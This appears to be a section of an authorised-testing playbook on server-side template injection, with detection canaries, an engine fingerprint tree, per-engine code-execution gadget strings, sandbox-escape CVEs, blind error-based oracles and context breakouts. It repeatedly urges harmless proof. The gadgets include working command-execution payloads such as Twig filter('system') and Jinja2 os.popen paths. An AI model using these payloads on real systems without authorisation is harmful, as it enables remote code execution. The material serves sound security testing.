# 03 — Server-side template injection

## Detect (safe) — `bin/ssti-probe`
Unique arithmetic canaries (`{{1847*593}}` → `1095271`), engine fingerprint, engine error signatures.
Also test where the input is RENDERED LATER: email subject/body previews, PDF/invoice templates, profile names shown
in notifications, error pages, "customize message" fields. Submit the canary, then trigger the render
(send test email to YOUR inbox, export the PDF, view the notification) and look for the product.
Blind SSTI: no output anywhere → time (`{{range(...)}}` loops are DoS-ish: DON'T) → use an OOB DNS lookup instead.

## Fingerprint tree
```
{{7*7}}=49 ─┬─ {{7*'7'}} = 7777777 → Jinja2 / Nunjucks (Python / Node)
            └─ {{7*'7'}} = 49      → Twig (PHP)
${7*7}=49  ─┬─ ${"z".join("ab")} = azb → Mako (Python)
            ├─ ${"a"?upper_case} = A    → FreeMarker (Java)
            └─ else → JSP/Spring EL, Groovy, JS template literal (eval!), Velocity ($x)
<%= 7*7 %>=49 → ERB (Ruby) if "a".upcase works, else EJS (Node)
#{7*7}=49 → Ruby string interpolation, Slim, Pug (#{}), JSF EL
*{7*7} / [[${7*7}]] → Thymeleaf (Java, Spring)       @(7*7) → Razor (.NET)
{7*7} → Smarty (PHP)    {{=7*7}} → doT.js    ${{7*7}} → Jinja-like / Angular-in-server
```

## Engine notes (what proves RCE without harm)
After detection, the PROOF step is: evaluate a harmless function that shows code execution class, NOT a shell
command — e.g. read a config object, call a method that only exists with code-exec reach. Then checkpoint (08)
before any OS-command proof. Know the canonical paths so you can explain impact:
- **Jinja2**: `{{config}}`, `{{self.__init__.__globals__}}` → `os.popen` reachable via `cycler/joiner/namespace.__init__.__globals__.os`.
  Sandbox (`SandboxedEnvironment`): look for `|attr` bypasses, format-string escapes.
- **Twig**: `{{_self.env}}` (Twig 1), `filter('system')`/`map('system')` callbacks (Twig ≥1.41/2/3): `{{['id']|filter('system')}}`.
- **FreeMarker**: `<#assign ex="freemarker.template.utility.Execute"?new()>` — blocked if `new_builtin_class_resolver` is safe;
  `?api` exposure, `${object?api.class.protectionDomain...}`.
- **Velocity**: `$class.inspect(...)`, `#set($x=$e.getClass().forName('java.lang.Runtime'))`.
- **Thymeleaf**: SpEL inside `__${...}__::.x` preprocessing (view-name injection when the return value is user-controlled).
- **Mako**: `${self.module.cache.util.os}`, `<% import os %>`.
- **ERB**: `<%= `cmd` %>`, `<%= IO.popen(...) %>`. **EJS**: `outputFunctionName`/`escapeFunction` option pollution (EJS < 3.1.10).
- **Handlebars** (Node): `{{#with "s" as |string|}}` constructor chain (old versions), prototype access is disabled in ≥4.6.
- **Pug**: `#{global.process.mainModule.require('child_process')...}`. **Nunjucks**: `range.constructor("return global.process...")()`.
- **Smarty**: `{system('id')}` (old), `{Smarty_Internal_Write_File::writeFile(...)}` — never write files.
- **Razor**: `@System.Diagnostics.Process.Start(...)`. **Tornado**: `{% import os %}{{os.popen(...)}}`.
- **Django templates**: no code exec usually → impact = info disclosure (`{{settings.SECRET_KEY}}` — report, don't use it).

## Not SSTI (false positives)
- Client-side AngularJS/Vue evaluation (`{{7*7}}` rendered in the BROWSER) = CSTI → XSS (hand off to xss-agent).
  Check: is `49` in the RAW HTTP response? Server-side only if yes.
- Calculators/search that legitimately compute math. Check the canary inside text that shouldn't be computed.

## Where SSTI hides (beyond reflected params)
- Fields rendered LATER by a template: email subject/body, notification text, invoice/PDF templates, "custom message",
  profile name shown in emails, error pages that echo the URL, marketing/CMS page builders, webhook payload templates,
  report titles, Slack/Teams message templates, "preview" endpoints of any template editor.
- Admin/tenant template editors (Shopify-like Liquid, CMS Twig/Freemarker editors): often "by design" — the bug is the
  SANDBOX ESCAPE (code exec beyond what the feature allows). Read the program rules: tenant-admin → host RCE is valid.
- Headers/paths reflected in error templates (`404 – /path not found` rendered through the engine).
- Server-side rendered JS frameworks with string templates (EJS/Pug options, Handlebars compile of user input).
- Spring `return "view-" + userInput` → Thymeleaf view-name expression preprocessing `__${…}__::.x`.

## Detection ladder (all harmless)
1. Canary math with UNIQUE numbers (`bin/ssti-probe`) — never `7*7` alone (49 appears everywhere).
2. Polyglot error probe: `${{<%[%'"}}%\.` → a 500 / engine stack trace = template parsing reached.
3. Syntax-error pairs (from "Successful Errors", vladko312, PortSwigger Top-10 2025 #1): send a VALID expression and a
   BROKEN one with the same characters — `(3*4/2)` vs `3*)2(/4`, `((7*8)/(2*4))` vs `7)(*)8)(2/(*4`. Different
   responses (200 vs 500, different length) = your input is evaluated as code even when output is invisible.
4. Language tells (evaluate inside the confirmed expression context):
   Python `'a'.join('bc')` → `bac` · PHP `'2'+'3'` → 5 · Ruby `(2+3).to_s` → `5` · Node `typeof(1)+2` → `number2` ·
   Elixir `String.length("2")` → 1 · Java EL `"a".concat("b")` → `ab`.
5. Engine tells: the fingerprint tree above, `bin/rce-gadgets ssti <engine>` for engine-specific test strings.

## Blind SSTI / code injection without output (Successful Errors techniques)
**Error-based:** pick a function that FAILS and ECHOES its argument → the argument (your expression's value) shows up
in the error page. Use to read a harmless value (e.g. the Python/Java version), never secrets.
| language/engine | echoing error primitive |
|---|---|
| Python / Jinja2 | `getattr("", VALUE)` (no length limit) · Jinja2 `{{ cycler.__init__.__globals__.__builtins__.getattr("", VALUE) }}` · `{% include VALUE %}` |
| PHP | `call_user_func(VALUE)` (fatal, reflected) · `include(VALUE)` / `fopen(VALUE,"r")` (warning — may be hidden) |
| Java SpEL | `T(java.lang.Integer).valueOf(VALUE)` · OGNL `VALUE/0` · FreeMarker `${ VALUE?new() }` · Velocity `#include(VALUE)` |
| Ruby | `File.read(VALUE)` (reads a NON-existent path named after the value → error echoes it) |
| Node | `require(VALUE)` · `""["x"][VALUE]` |
| Elixir | `[1,2][VALUE]` |
Generic first probe: `(1/0).zxy.zxy` (division error in most languages).

**Boolean error-based blind:** oracle `1/(CONDITION)` → true = normal response, false = division-by-zero error. Compare
responses (ignore first request, ~5% length tolerance). Per language: Python `1/bool(COND)` · PHP `1/(true && COND)` ·
SpEL `1/((COND)?1:0)+""` · Node `[""][0 + !(COND)]["length"]` · Ruby `1/(!!(COND)&&1||0)` · Elixir `1/((COND)&&1||0)`.
Use it to PROVE evaluation (`COND` = `1==1` vs `1==2`), not to extract data.
SSTImap implements these (`--technique E,B`); the human installs/runs it if wanted.

**Time-based:** `sleep` via the engine (Jinja2 `__import__('time').sleep(5)`) is code execution already — it's rung 2
proof but requires reaching a module import; prefer the boolean oracle first.

## Sandboxes and what "escape" means
- **Jinja2 SandboxedEnvironment**: blocks `_`-prefixed attrs. Escape history: `str.format`/`format_map`
  (CVE-2016-10745, CVE-2019-10906), indirect `str.format` reference (CVE-2024-56326, fixed 3.1.5), `|attr` filter reaching
  `format` (CVE-2025-27516, fixed 3.1.6). Version < 3.1.6 + sandboxed engine = test these first.
- **Twig sandbox**: CVE-2022-23614 (sandbox + `sort` filter with a non-closure callable → `system`; fixed 2.14.11 / 3.3.8); 3.x sandbox policy bypasses
  via `__toString` of allowed objects. Without sandbox: `{{['id']|filter('system')}}`, `|map('system')`, `|reduce`.
- **FreeMarker**: `?new` blocked by `TemplateClassResolver.SAFER_RESOLVER`/`ALLOWS_NOTHING_RESOLVER`; then `?api`
  (if `api_builtin_enabled`) → `object?api.class.getResource(...)`/ProtectionDomain classloader chains (versions < 2.3.30).
- **Velocity**: `$class` tool present? `#set($x='')$x.class.forName(...)`; SecureUberspector blocks reflection.
- **Handlebars (JS)**: prototype access disabled ≥ 4.6.0 → escapes only via helpers the app registers.
- **Pebble**: `{{ variable.getClass().forName(...) }}` blocked in newer versions (method access policy).
- **Thymeleaf ≥ 3.0.12**: restricts `T()` and static class access in expressions; view-name injection still works on
  some versions with `__${T(...)}__` variants — check version.
- **Liquid**: no code exec by design → impact is info disclosure via exposed objects, not RCE.
- **Django**: no code exec → `{{settings.SECRET_KEY}}`-style info disclosure only through objects passed to context
  (e.g. `{{messages.storages.0.signer.key}}`) — report as info disclosure of signing key (→ session forgery → maybe
  pickle-deserialization RCE if PickleSerializer is used; checkpoint).

## Context breakouts (input lands INSIDE an existing tag)
- Inside `{{ user.name }}`-style expression where your value is a string literal: close the string + expression:
  `'}}{{1847*593}}{{'` / `"}}{{1847*593}}`.
- Inside `{% if VALUE %}` → `1 %}{{1847*593}}{% if 1`.
- Inside a comment `{# … #}` → `#}{{1847*593}}{#`.
- Code context (Tornado/Mako "code" injection, value inserted into `{{ user.method }}`): `name}}{{1847*593`.
- SSTImap's per-engine `contexts` (prefix/suffix/closures) list these — `bin/rce-gadgets ssti <engine>`.

## Reporting notes
Engine + version, the exact rendering location, whether it needs auth (who can edit the template), and the proof rung.
For sandboxed engines, say exactly which sandbox and what the escape reaches.
